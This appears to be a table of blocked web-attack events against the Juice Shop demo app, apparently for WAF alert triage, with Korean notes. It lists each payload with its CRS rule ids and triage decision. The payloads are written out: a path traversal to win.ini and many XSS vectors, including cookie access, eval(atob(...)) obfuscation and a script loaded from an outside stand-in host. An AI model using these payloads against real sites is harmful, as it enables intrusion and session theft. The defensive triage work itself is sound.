| fccb5a1f | WEB_ATTACK_BLOCKED | GET /ftp/{file} file | `..%5c..%5cwindows%5cwin.ini` | unknown: 920440,930130 | MANUAL_REQUIRED (이유 1), LOW | 같음 | incidentType: 판정이 unknown이라 표로 정하지 않는다. 막은 규칙과 라벨로 본 제안 |
| 02fb79af | WEB_ATTACK_BLOCKED | GET /rest/saveLoginIp True-Client-IP | `banner <img src=x onerror=alert('banner')>` | content: 941120 | NO_ACTION, LOW | 같음 |  |
| 06fa1739 | WEB_ATTACK_BLOCKED | GET /rest/saveLoginIp True-Client-IP | `memo <img src=x onerror=console.log(1)>` | content: 941120 | NO_ACTION, LOW | 같음 |  |
| 31d422ae | WEB_ATTACK_BLOCKED | GET /rest/saveLoginIp True-Client-IP | `<svg><set onbegin=alert(1) attributeName=x>` | content: 941120 | NO_ACTION, LOW | 같음 |  |
| 3f8c0b90 | WEB_ATTACK_BLOCKED | GET /rest/saveLoginIp True-Client-IP | `check <img src=x oncontextmenu=alert(1)>` | content: 941120 | NO_ACTION, LOW | 같음 |  |
| 85bf6412 | WEB_ATTACK_BLOCKED | GET /rest/saveLoginIp True-Client-IP | `<img onload=alert(window.location) src=/assets/public/images/JuiceShop_Logo.png>` | content: 941120 | NO_ACTION, LOW | 같음 |  |
| 184a31a3 | WEB_ATTACK_BLOCKED | GET /rest/user/security-question email | `그림 <script>alert(String.fromCharCode(88))</script>@example.com` | content: 934100 | NO_ACTION, LOW | 같음 |  |
| 43a9d723 | WEB_ATTACK_BLOCKED | GET /rest/user/security-question email | `lee+최고예요<script>alert('최고')</script>@example.org` | content: 941100 | NO_ACTION, LOW | 같음 |  |
| 637e5584 | WEB_ATTACK_BLOCKED | GET /rest/user/security-question email | `maria.g@example.net (event <script>window.name='juice'</script>)` | content: 941100 | NO_ACTION, LOW | 같음 |  |
| 7085722d | WEB_ATTACK_BLOCKED | GET /rest/user/security-question email | `han.sora@example.net'-alert (1)-'` | content: 941390 | NO_ACTION, LOW | 같음 |  |
| ae744984 | WEB_ATTACK_BLOCKED | GET /rest/user/security-question email | `<script src=https://blog.juice.invalid/lib.js></script>@example.org` | content: 941100 | NO_ACTION, LOW | 같음 |  |
| 02e51d83 | WEB_ATTACK_BLOCKED | POST /api/Complaints message | `data:text/html,<script>alert(1)</script>` | content: 934170 | NO_ACTION, LOW | 같음 |  |
| 42e103b0 | WEB_ATTACK_BLOCKED | POST /api/Complaints message | `page <b onclick=alert(1)>강추</b>` | content: 941100 | NO_ACTION, LOW | 같음 |  |
| bbbb4504 | WEB_ATTACK_BLOCKED | POST /api/Complaints message | `story');prompt (1)//` | content: 941390 | NO_ACTION, LOW | 같음 |  |
| c36d317c | WEB_ATTACK_BLOCKED | POST /api/Complaints message | `<style onload=alert(document.cookie)></style>` | content: 941100 | NO_ACTION, LOW | 같음 |  |
| fe50a454 | WEB_ATTACK_BLOCKED | POST /api/Complaints message | `<img src=x onerror=eval(atob('YWxlcnQoMSk='))>` | content: 933160 | NO_ACTION, LOW | 같음 |  |
| 69e5bf4d | WEB_ATTACK_BLOCKED | POST /api/Feedbacks comment | `"+document.cookie+"` | content: 941180 | NO_ACTION, LOW | 같음 |  |
| 8d9b34c6 | WEB_ATTACK_BLOCKED | POST /api/Feedbacks comment | `맛있어요' onmouseover='print()` | content: 941100 | NO_ACTION, LOW | 같음 |  |
| 9d32d088 | WEB_ATTACK_BLOCKED | POST /api/Feedbacks comment | `" onfocus="alert(window.location)" autofocus="` | content: 941100 | NO_ACTION, LOW | 같음 |  |
| aabe7258 | WEB_ATTACK_BLOCKED | POST /api/Feedbacks comment | `" onclick="alert(1)" x="` | content: 941100 | NO_ACTION, LOW | 같음 |  |
| c0a35bc0 | WEB_ATTACK_BLOCKED | POST /api/Feedbacks comment | `javascript:alert(document.domain)` | content: 941170 | NO_ACTION, LOW | 같음 |  |
| 1896fc12 | WEB_ATTACK_BLOCKED | POST /profile username | `nice <li onmouseover=alert(1)>item</li>` | content: 941100 | NO_ACTION, LOW | 같음 |  |
| 1dbe940d | WEB_ATTACK_BLOCKED | POST /profile username | `<object data=data:text/html,juice onload=alert(1)></object>` | content: 941100 | NO_ACTION, LOW | 같음 |  |
| 5cf3e154 | WEB_ATTACK_BLOCKED | POST /profile username | `<isindex action=javascript:alert(document.domain) type=image>` | content: 941100 | NO_ACTION, LOW | 같음 |  |
| cc2bf6b8 | WEB_ATTACK_BLOCKED | POST /profile username | `summer" onsale=1 onclick="print()` | content: 941100 | NO_ACTION, LOW | 같음 |  |
| ef52640f | WEB_ATTACK_BLOCKED | POST /profile username | `cool <keygen onfocus=alert(1) autofocus>` | content: 941100 | NO_ACTION, LOW | 같음 |  |
